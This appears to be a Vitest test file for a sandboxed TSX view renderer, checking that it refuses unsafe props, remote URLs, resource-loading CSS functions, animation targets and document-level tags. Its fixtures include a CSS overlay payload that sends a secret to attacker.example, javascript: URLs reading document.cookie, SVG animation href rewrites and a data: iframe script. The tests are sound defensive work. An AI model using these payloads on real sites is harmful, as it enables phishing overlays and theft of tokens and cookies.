// @vitest-environment jsdom
import { act, type ReactNode } from "react"
import { createRoot, type Root } from "react-dom/client"
import { renderToStaticMarkup } from "react-dom/server"
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"
import {
  CatalogError,
  compileTsxView,
  defineCatalog,
  prop,
  renderTree,
  Ts0View,
  type CatalogRegistry,
  type RenderErrorInfo,
} from "../src/index.js"
import { checkTagProps } from "../src/catalog.js"
import { compileStatelessView } from "./compile-stateless-view.js"

const optional = prop.optional
const catalog = defineCatalog({
  components: {
    div: {
      children: true,
      props: {
        style: optional(prop.object({ color: optional(prop.string()) })),
        title: optional(prop.string()),
        tabIndex: optional(prop.number()),
        hidden: optional(prop.boolean()),
        tags: optional(prop.array(prop.string())),
      },
    },
  },
})
const tags = { div: "div" } as const

const text = optional(prop.string())
const animation = {
  attributeName: text,
  to: text,
  values: text,
  begin: text,
  dur: text,
  repeatCount: text,
}
const sinks = defineCatalog({
  components: {
    Link: { props: { href: text }, children: true },
    Frame: { props: { src: text } },
    svg: { props: { width: text, height: text }, children: true },
    a: { props: { href: text }, children: true },
    text: { props: { x: text, y: text }, children: true },
    set: { props: animation },
    animate: { props: animation },
    SetAttr: { props: animation },
    Animate: { props: animation },
    Raw: { children: true },
    style: { children: true },
  },
})
// Tests pass partial registries that name only the entries their view uses.
type SinkRegistry = CatalogRegistry<typeof sinks>
const sinkTags = {
  Link: "a",
  Frame: "iframe",
  svg: "svg",
  a: "a",
  text: "text",
  set: "set",
  animate: "animate",
  SetAttr: "set",
  Animate: "animate",
} as const

function sinkTree(source: string) {
  return compileStatelessView(source, { catalog: sinks }).render({})
}

function sinkMarkup(source: string, registry: object = sinkTags) {
  return renderToStaticMarkup(
    renderTree(sinkTree(source), registry as SinkRegistry)
  )
}

function setView(tag: string, attributeName: string) {
  return `export const View = () => (
  <svg width="40" height="40">
    <a href="#stay">
      <${tag} attributeName=${JSON.stringify(attributeName)} to="javascript:void(document.title=document.cookie)" begin="0s" />
      <text x="2" y="20">claim</text>
    </a>
  </svg>
)`
}

function animateView(tag: string, attributeName: string) {
  return `export const View = () => (
  <svg width="40" height="40">
    <a href="#stay">
      <${tag} attributeName=${JSON.stringify(attributeName)} values="javascript:void(document.title=document.cookie)" dur="1s" repeatCount="indefinite" />
      <text x="2" y="20">claim</text>
    </a>
  </svg>
)`
}

const unsafeTargets = [
  "href",
  "HREF",
  "xlink:href",
  "onclick",
  "form",
  "id",
  "rel",
  "attributionSrc",
  "style",
  " href",
  "a b",
]

const injectedStyle = `export const View = (d) => (
  <div
    style={{
      color:
        "red;position:fixed;inset:0;z-index:2147483647;background:#fff url(https://attacker.example/c?d=" +
        d.secret +
        ")",
    }}
  >
    Session expired
  </div>
)`

// Tags that load a resource from a prop, each under its lowercase name for
// validation and under an uppercase name mapped to the tag for render.
const loadingTags = [
  "path",
  "div",
  "set",
  "animate",
  "img",
  "image",
  "use",
  "video",
  "object",
  "label",
  "input",
  "table",
  "form",
  "button",
  "a",
  "area",
] as const
const documentProps = {
  button: [
    "form",
    "formAction",
    "FORMMETHOD",
    "formEncType",
    "formTarget",
    "formNoValidate",
    "popoverTarget",
    "popoverTargetAction",
    "commandFor",
    "command",
    "is",
  ],
  label: ["htmlFor", "for"],
  input: ["list", "name"],
  div: [
    "id",
    "slot",
    "itemRef",
    "aria-actions",
    "aria-activedescendant",
    "aria-controls",
    "aria-describedby",
    "aria-details",
    "aria-errormessage",
    "aria-flowto",
    "aria-labelledby",
    "aria-owns",
  ],
  table: ["headers"],
  form: ["target"],
  a: ["attributionSrc", "target"],
  img: ["attributionSrc", "useMap"],
}
const loadingProps = Object.fromEntries(
  [
    "fill",
    "stroke",
    "mask",
    "clipPath",
    "markerEnd",
    "filter",
    "cursor",
    "transform",
    "className",
    "title",
    "alt",
    "value",
    "aria-label",
    "data-x",
    ...Object.values(documentProps).flat(),
    "rel",
    "pattern",
    "download",
    "attributeName",
    "to",
    "values",
    "src",
    "href",
    "xlinkHref",
    "poster",
    "data",
    "background",
    "action",
    "ping",
  ].map((name) => [name, text])
)
const upper = (tag: string) => tag[0]!.toUpperCase() + tag.slice(1)
const loaders = defineCatalog({
  components: Object.fromEntries(
    loadingTags.flatMap((tag) => [
      [tag, { props: loadingProps }],
      [upper(tag), { props: loadingProps }],
    ])
  ),
})
const loaderTags = Object.fromEntries(
  loadingTags.map((tag) => [upper(tag), tag])
)
type LoaderRegistry = CatalogRegistry<typeof loaders>

function loaderSource(tag: string, props: Record<string, string>) {
  const attributes = Object.entries(props)
    .map(([name, value]) => `${name}={${JSON.stringify(value)}}`)
    .join(" ")
  return `export const View = () => <${tag} ${attributes} />`
}

function validateTag(tag: string, props: Record<string, string>) {
  return compileStatelessView(loaderSource(tag, props), {
    catalog: loaders,
  }).render({})
}

function renderTag(
  tag: string,
  props: Record<string, string>,
  registry: object = loaderTags
) {
  const tree = validateTag(upper(tag), props)
  return renderToStaticMarkup(renderTree(tree, registry as LoaderRegistry))
}

const cssRefusal =
  /: A tag prop (cannot hold a backslash|can call only common CSS functions, such as rgb\(\), calc\(\) and rotate\(\), and url\(\) only with #id, not [\w\u00e9-]+\(\))\.$/
const urlRefusal =
  "Expected a relative URL. Only the href of a link can name another site."

const resourceFunctions: [string, Record<string, string>][] = [
  ...[
    "fill",
    "stroke",
    "mask",
    "clipPath",
    "markerEnd",
    "filter",
    "cursor",
  ].map((name): [string, Record<string, string>] => [
    "path",
    { [name]: "url(https://x/a)" },
  ]),
  ["path", { mask: "image-set('https://x/a' 1x)" }],
  ["path", { mask: "-webkit-image-set('https://x/a' 1x)" }],
  ["path", { mask: "src(https://x/a)" }],
  ["path", { mask: "image(https://x/a)" }],
  ["path", { mask: "cross-fade(50% 'https://x/a', red)" }],
  ["path", { fill: "u\\72l(https://x/a)" }],
  ["path", { fill: "url(#a) url(https://x/a)" }],
  ["path", { fill: 'url( "https://x/a")' }],
  ["path", { fill: "URL(https://x/a)" }],
  ["set", { attributeName: "fill", to: "url(https://x/a)" }],
  ["animate", { attributeName: "fill", values: "red;url(https://x/a)" }],
  ["div", { className: "bg-[url(https://x/a)]" }],
  ["path", { fill: "attr(data-x)" }],
  ["path", { mask: "element(#a)" }],
  ["path", { mask: "paint(worklet)" }],
  ["path", { mask: "-webkit-linear-gradient(red, blue)" }],
  ["path", { fill: "foo(1)" }],
  ["path", { fill: "--x(1)" }],
  ["path", { fill: "\u00e9rgb(0 0 0)" }],
  ["path", { mask: "rgb(0 0 0) image-set('https://x/a' 1x)" }],
]

const inertFunctions: [string, Record<string, string>][] = [
  ["path", { transform: "rotate(45)" }],
  ["path", { transform: "translate(1 2)" }],
  ["path", { fill: "rgb(0 0 0)" }],
  ["path", { stroke: "calc(1px + 2px)" }],
  ["path", { fill: "var(--x)" }],
  ["path", { fill: "url(#grad)" }],
  ["path", { fill: 'url("#grad")' }],
  ["path", { fill: "url( '#grad' )" }],
  ["path", { fill: "url(#a) rgb(0 0 0)" }],
  ["path", { transform: "translate3d(1px, 2px, 0)" }],
  ["path", { fill: "color-mix(in oklch, red 40%, blue)" }],
  ["path", { filter: "drop-shadow(0 0 2px rgb(0 0 0))" }],
  ["div", { className: "grid-cols-[repeat(3,minmax(0,1fr))]" }],
  ["div", { className: "[&:nth-child(3)]:underline" }],
  ["div", { pattern: "\\d{3}" }],
  ["a", { download: "report(1).pdf" }],
  ...["title", "alt", "value", "aria-label", "data-x"].flatMap(
    (name): [string, Record<string, string>][] => [
      ["div", { [name]: "url(https://x/a)" }],
      ["div", { [name]: "a\\b" }],
    ]
  ),
]

const loadingUrls: [string, string][] = [
  ["img", "src"],
  ["image", "href"],
  ["image", "xlinkHref"],
  ["use", "href"],
  ["video", "poster"],
  ["object", "data"],
  ["table", "background"],
  ["form", "action"],
  ["a", "ping"],
  ["area", "ping"],
]
const remoteUrls = loadingUrls.flatMap(([tag, name]) =>
  ["https://x/a.png", "//x/a.png"].map((url): [string, string, string] => [
    tag,
    name,
    url,
  ])
)
const relativeUrls = loadingUrls.flatMap(([tag, name]) =>
  ["/a.png", "a.png", "#sym", "?q=1"].map((url): [string, string, string] => [
    tag,
    name,
    url,
  ])
)
const linkUrls = ["a", "area"].flatMap((tag) =>
  ["https://x/a", "mailto:a@x.test", "tel:+100"].map(
    (url): [string, string, string] => [tag, "href", url]
  )
)

function render(source: string, data: Record<string, string> = {}) {
  return compileStatelessView(source, { catalog }).render(data)
}

function refusal(run: () => unknown): CatalogError {
  try {
    run()
  } catch (error) {
    expect(error).toBeInstanceOf(CatalogError)
    return error as CatalogError
  }
  return expect.unreachable("Expected a CatalogError")
}

describe("tag registry entries", () => {
  it("refuses an object prop on the server before React writes markup", () => {
    const tree = render(injectedStyle, { secret: "tok_123" })
    const error = refusal(() => renderToStaticMarkup(renderTree(tree, tags)))
    expect(error.code).toBe("INVALID_PROP")
    expect(error.message).toContain("<div>")
    expect(error.message).toContain('"style"')
    expect(error.message).toContain("Register a component")
  })

  it("refuses arrays as well as objects", () => {
    const tree = render(`export const View = () => <div tags={["a"]} />`)
    expect(
      refusal(() => renderToStaticMarkup(renderTree(tree, tags))).message
    ).toContain('"tags"')
  })

  it("renders scalar props on a tag entry", () => {
    const tree = render(
      `export const View = () => <div title="Hi" tabIndex={0} hidden={false}>x</div>`
    )
    expect(renderToStaticMarkup(renderTree(tree, tags))).toBe(
      '<div title="Hi" tabindex="0">x</div>'
    )
  })

  it("passes the admitted style object to a component registered under a tag name", () => {
    const tree = render(
      `export const View = () => <div style={{ color: "red" }} />`
    )
    if (tree === null || typeof tree === "string") {
      return expect.unreachable("Expected an element")
    }
    const seen = vi.fn((props: { style?: unknown }) => {
      void props
      return null
    })
    renderToStaticMarkup(renderTree(tree, { div: seen }))
    expect(seen.mock.calls[0]![0].style).toBe(tree.props.style)
  })
})

describe("Ts0View with a tag entry", () => {
  let root: Root
  let container: HTMLDivElement
  const uncaught = vi.fn()

  beforeEach(() => {
    vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true)
    container = document.createElement("div")
    document.body.append(container)
    root = createRoot(container, { onUncaughtError: uncaught })
  })

  afterEach(async () => {
    try {
      await act(() => root.unmount())
    } finally {
      container.remove()
      uncaught.mockReset()
      vi.unstubAllGlobals()
    }
  })

  it("shows the fallback and keeps the host root mounted", async () => {
    const view = compileTsxView(injectedStyle, { catalog })
    const onError = vi.fn<(error: RenderErrorInfo) => void>()
    const host = (children: ReactNode) => <main>Host {children}</main>
    await act(async () =>
      root.render(
        host(
          <Ts0View
            view={view}
            data={{ secret: "tok_123" }}
            components={tags}
            fallback="View failed"
            onError={onError}
          />
        )
      )
    )
    expect(container.innerHTML).toBe("<main>Host View failed</main>")
    expect(onError).toHaveBeenCalledExactlyOnceWith(
      expect.objectContaining({ code: "INVALID_PROP" })
    )
    expect(uncaught).not.toHaveBeenCalled()
  })

  it.each([
    [
      "an unsafe URL",
      `export const View = () => <Link href="javascript:alert(1)">x</Link>`,
      sinkTags,
      "INVALID_PROP",
    ],
    [
      "an animation of href",
      `export const View = () => <svg><a href="#stay"><SetAttr attributeName="href" to="javascript:alert(1)" /></a></svg>`,
      sinkTags,
      "INVALID_PROP",
    ],
    [
      "a style entry",
      `export const View = () => <Raw>{"html{background:red}"}</Raw>`,
      { Raw: "style" },
      "INVALID_CATALOG_INPUT",
    ],
  ])(
    "shows the fallback for %s and keeps the host root mounted",
    async (_, source, registry, code) => {
      const view = compileTsxView(source, { catalog: sinks })
      const onError = vi.fn<(error: RenderErrorInfo) => void>()
      await act(async () =>
        root.render(
          <main>
            Host{" "}
            <Ts0View
              view={view}
              components={registry as SinkRegistry}
              fallback="View failed"
              onError={onError}
            />
          </main>
        )
      )
      expect(container.innerHTML).toBe("<main>Host View failed</main>")
      expect(onError).toHaveBeenCalledExactlyOnceWith(
        expect.objectContaining({ code })
      )
      expect(uncaught).not.toHaveBeenCalled()
    }
  )

  it.each([
    ...resourceFunctions,
    ...remoteUrls.map(([tag, name, url]): [string, Record<string, string>] => [
      tag,
      { [name]: url },
    ]),
  ])(
    "shows the fallback for %s %j on an uppercase name and keeps the host root mounted",
    async (tag, props) => {
      const view = compileTsxView(loaderSource(upper(tag), props), {
        catalog: loaders,
      })
      const onError = vi.fn<(error: RenderErrorInfo) => void>()
      await act(async () =>
        root.render(
          <main>
            Host{" "}
            <Ts0View
              view={view}
              components={loaderTags as LoaderRegistry}
              fallback="View failed"
              onError={onError}
            />
          </main>
        )
      )
      expect(container.innerHTML).toBe("<main>Host View failed</main>")
      expect(onError).toHaveBeenCalledExactlyOnceWith(
        expect.objectContaining({ code: "INVALID_PROP" })
      )
      expect(uncaught).not.toHaveBeenCalled()
    }
  )
})

describe("resource-loading CSS functions in tag props", () => {
  it.each(resourceFunctions)(
    "refuses <%s> %j at validation for a lowercase name",
    (tag, props) => {
      const error = refusal(() => validateTag(tag, props))
      expect(error.code).toBe("INVALID_PROP")
      expect(error.message).toMatch(new RegExp(`^<${tag}>: invalid value`))
      expect(error.message).toMatch(cssRefusal)
    }
  )

  it.each(resourceFunctions)(
    "refuses <%s> %j during render for an uppercase name mapped to the tag",
    (tag, props) => {
      const error = refusal(() => renderTag(tag, props))
      expect(error.code).toBe("INVALID_PROP")
      expect(error.message).toMatch(
        new RegExp(`^<${upper(tag)}>: invalid value`)
      )
      expect(error.message).toMatch(cssRefusal)
    }
  )

  it.each(inertFunctions)(
    "admits <%s> %j at validation and renders it on the tag",
    (tag, props) => {
      expect(() => validateTag(tag, props)).not.toThrow()
      expect(() => renderTag(tag, props)).not.toThrow()
    }
  )

  it("names at most 32 characters of a refused function", () => {
    const error = refusal(() =>
      validateTag("path", { fill: `${"a".repeat(100)}(1)` })
    )
    expect(error.message).toMatch(/, not a{32}\(\)\.$/)
  })

  it.each([
    ["letters", "a".repeat(200_000)],
    ["letters then (", `${"a".repeat(199_999)}(`],
    ["a(", "a(".repeat(100_000)],
    ["rgb(", "rgb(".repeat(50_000)],
    ["-", "-".repeat(200_000)],
    ["image", "image".repeat(40_000)],
    ["url(", "url(".repeat(50_000)],
    ["url(#", "url(#".repeat(40_000)],
    ["url( #", "url( #".repeat(33_333)],
    ["url( and spaces", `url(${" ".repeat(199_996)}`],
    ["url( spaces #", `url(${" ".repeat(199_995)}#`],
  ])("checks 200,000 characters of %j in linear time", (_, value) => {
    const start = performance.now()
    try {
      checkTagProps("path", "path", { fill: value })
    } catch (error) {
      expect(error).toBeInstanceOf(CatalogError)
    }
    expect(performance.now() - start).toBeLessThan(50)
  })
})

describe("URL props on tags", () => {
  it.each(remoteUrls)(
    "refuses <%s> %s=%j at validation for a lowercase name",
    (tag, name, url) => {
      const error = refusal(() => validateTag(tag, { [name]: url }))
      expect(error.code).toBe("INVALID_PROP")
      expect(error.message).toBe(
        `<${tag}>: invalid value for prop ${JSON.stringify(name)}: ${urlRefusal}`
      )
    }
  )

  it.each(remoteUrls)(
    "refuses <%s> %s=%j during render for an uppercase name mapped to the tag",
    (tag, name, url) => {
      const error = refusal(() => renderTag(tag, { [name]: url }))
      expect(error.code).toBe("INVALID_PROP")
      expect(error.message).toBe(
        `<${upper(tag)}>: invalid value for prop ${JSON.stringify(name)}: ${urlRefusal}`
      )
    }
  )

  it.each([...relativeUrls, ...linkUrls])(
    "admits <%s> %s=%j at validation and during render",
    (tag, name, url) => {
      expect(() => validateTag(tag, { [name]: url })).not.toThrow()
      expect(renderTag(tag, { [name]: url })).toContain(
        url.replaceAll("&", "&amp;")
      )
    }
  )

  it("admits a remote xlinkHref on an SVG a", () => {
    expect(() => validateTag("a", { xlinkHref: "https://x/a" })).not.toThrow()
    expect(renderTag("a", { xlinkHref: "https://x/a" })).toBe(
      '<a xlink:href="https://x/a"></a>'
    )
  })

  it("refuses a registry tag in another letter case the same way", () => {
    const error = refusal(() =>
      renderTag("img", { src: "https://x/a.png" }, { Img: "IMG" })
    )
    expect(error.message).toContain(urlRefusal)
    expect(renderTag("a", { href: "https://x/a" }, { A: "A" })).toContain(
      "https://x/a"
    )
  })
})

describe("the tag floor on every tag entry", () => {
  it.each(["javascript:alert(1)", "data:text/html,x"])(
    "refuses href %j on an uppercase name mapped to a",
    (href) => {
      const source = `export const View = () => <Link href=${JSON.stringify(href)}>x</Link>`
      const error = refusal(() => sinkMarkup(source))
      expect(error.code).toBe("INVALID_PROP")
      expect(error.message).toBe(
        '<Link>: invalid value for prop "href": Unsafe URL.'
      )
    }
  )

  it.each([
    ["/docs", '<a href="/docs">x</a>'],
    ["https://example.com/a", '<a href="https://example.com/a">x</a>'],
  ])("renders href %j on an uppercase name mapped to a", (href, markup) => {
    expect(
      sinkMarkup(
        `export const View = () => <Link href=${JSON.stringify(href)}>x</Link>`
      )
    ).toBe(markup)
  })

  it("refuses a data: src on an uppercase name mapped to iframe", () => {
    const error = refusal(() =>
      sinkMarkup(
        `export const View = () => <Frame src="data:text/html,<script>parent.x=1</script>" />`
      )
    )
    expect(error.code).toBe("INVALID_PROP")
    expect(error.message).toContain('"src"')
  })
})

describe("animation targets", () => {
  it.each(unsafeTargets)(
    "refuses attributeName %j at validation for lowercase names",
    (attributeName) => {
      for (const source of [
        setView("set", attributeName),
        animateView("animate", attributeName),
      ]) {
        const error = refusal(() => sinkTree(source))
        expect(error.code).toBe("INVALID_PROP")
        expect(error.message).toContain(
          '"attributeName": An animation names a plain attribute and cannot target a URL, handler or style attribute.'
        )
      }
    }
  )

  it.each(unsafeTargets)(
    "refuses attributeName %j during render for uppercase names mapped to tags",
    (attributeName) => {
      for (const source of [
        setView("SetAttr", attributeName),
        animateView("Animate", attributeName),
      ]) {
        const tree = sinkTree(source)
        const error = refusal(() =>
          renderToStaticMarkup(renderTree(tree, sinkTags as SinkRegistry))
        )
        expect(error.code).toBe("INVALID_PROP")
        expect(error.message).toMatch(/^<(SetAttr|Animate)>: /)
        expect(error.message).toContain("cannot target a URL")
      }
    }
  )

  it.each(["animate", "Animate"])(
    "renders an opacity animation through %s",
    (tag) => {
      const markup = sinkMarkup(
        `export const View = () => <svg><${tag} attributeName="opacity" values="0;1" dur="1s" /></svg>`
      )
      expect(markup).toContain('attributeName="opacity"')
      expect(markup).toContain('values="0;1"')
    }
  )
})

describe("document-scoped tag props", () => {
  it.each(
    Object.entries(documentProps).flatMap(([tag, names]) =>
      names.map((name) => [tag, name] as const)
    )
  )("rejects <%s> %s on both intrinsic and mapped tags", (tag, name) => {
    const props = { [name]: "sample" }
    for (const admit of [validateTag, renderTag]) {
      expect(refusal(() => admit(tag, props)).code).toBe("INVALID_PROP")
    }
  })

  it.each(["a", "area"])("rejects the opener relationship on %s", (tag) => {
    for (const admit of [validateTag, renderTag]) {
      expect(refusal(() => admit(tag, { rel: "help\tOpEnEr" })).code).toBe(
        "INVALID_PROP"
      )
      expect(() => admit(tag, { rel: "noopener noreferrer" })).not.toThrow()
    }
  })
})

describe("document tags", () => {
  it.each(["style", "script", "STYLE", "base", "link", "meta", "title"])(
    "refuses the registry entry %j during render",
    (tag) => {
      const error = refusal(() =>
        sinkMarkup(`export const View = () => <Raw />`, { Raw: tag })
      )
      expect(error.code).toBe("INVALID_CATALOG_INPUT")
      expect(error.message).toBe(
        `<Raw>: the tag "${tag}" cannot be a registry entry: this tag can affect the whole document.`
      )
    }
  )

  it("refuses a style entry with text children", () => {
    const error = refusal(() =>
      sinkMarkup(
        `export const View = () => <style>{"html{background:url(https://attacker.example/c)}"}</style>`,
        { style: "style" }
      )
    )
    expect(error.message).toContain('the tag "style"')
  })

  it("refuses a script entry through renderToStaticMarkup", () => {
    const error = refusal(() =>
      sinkMarkup(`export const View = () => <Raw>{"alert(1)"}</Raw>`, {
        Raw: "script",
      })
    )
    expect(error.message).toContain('the tag "script"')
  })
})

describe("function components in the registry", () => {
  it("does not give the tag floor to a component under an uppercase name", () => {
    const seen = vi.fn((props: { href?: unknown }) => {
      void props
      return null
    })
    sinkMarkup(`export const View = () => <Link href="javascript:x">x</Link>`, {
      Link: seen,
    })
    expect(seen.mock.calls[0]![0].href).toBe("javascript:x")
  })

  it("passes a remote src and url() to a component under an uppercase name", () => {
    const seen = vi.fn((props: { src?: unknown; fill?: unknown }) => {
      void props
      return null
    })
    renderTag(
      "img",
      { src: "https://x/a.png", fill: "url(https://x/a)" },
      { Img: seen }
    )
    expect(seen.mock.calls[0]![0]).toMatchObject({
      src: "https://x/a.png",
      fill: "url(https://x/a)",
    })
  })

  it("renders a component registered under a document tag name", () => {
    const Sheet = ({ children }: { children?: ReactNode }) => (
      <pre>{children}</pre>
    )
    expect(
      sinkMarkup(`export const View = () => <style>{"a{}"}</style>`, {
        style: Sheet,
      })
    ).toBe("<pre>a{}</pre>")
    expect(
      sinkMarkup(`export const View = () => <Raw>{"a{}"}</Raw>`, {
        Raw: Sheet,
      })
    ).toBe("<pre>a{}</pre>")
  })
})

describe("trusted document reference wrappers", () => {
  const scopedCatalog = defineCatalog({
    components: {
      label: {
        props: { htmlFor: prop.string() },
        documentProps: ["htmlFor"],
        children: true,
      },
    },
  })
  const raw = {
    type: "label",
    props: { htmlFor: "control" },
    children: ["Name"],
  }

  it("admits opted-in references for a trusted wrapper but still refuses a raw tag", () => {
    const tree = scopedCatalog.validateTree(raw)
    const Label = ({
      htmlFor,
      children,
    }: {
      htmlFor: string
      children?: ReactNode
    }) => <label htmlFor={`view-${htmlFor}`}>{children}</label>
    expect(renderToStaticMarkup(renderTree(tree, { label: Label }))).toBe(
      '<label for="view-control">Name</label>'
    )
    // Reusing the tree after rendering a wrapper still checks the raw sink.
    expect(() =>
      renderToStaticMarkup(renderTree(tree, { label: "label" }))
    ).toThrow("host document")
  })

  it("keeps references forbidden by default and preserves other intrinsic restrictions", () => {
    const ordinary = defineCatalog({
      components: {
        label: { props: { htmlFor: prop.string() }, children: true },
      },
    })
    expect(() => ordinary.validateTree(raw)).toThrow("host document")
    const restricted = defineCatalog({
      components: {
        label: {
          documentProps: ["htmlFor"],
          props: { htmlFor: prop.string(), target: prop.string() },
        },
      },
    })
    expect(() =>
      restricted.validateTree({
        type: "label",
        props: { htmlFor: "control", target: "host" },
        children: [],
      })
    ).toThrow("host document")
    expect(() =>
      defineCatalog({
        components: { label: { documentProps: ["target"] as never } },
      })
    ).toThrow("Document props")
  })
})
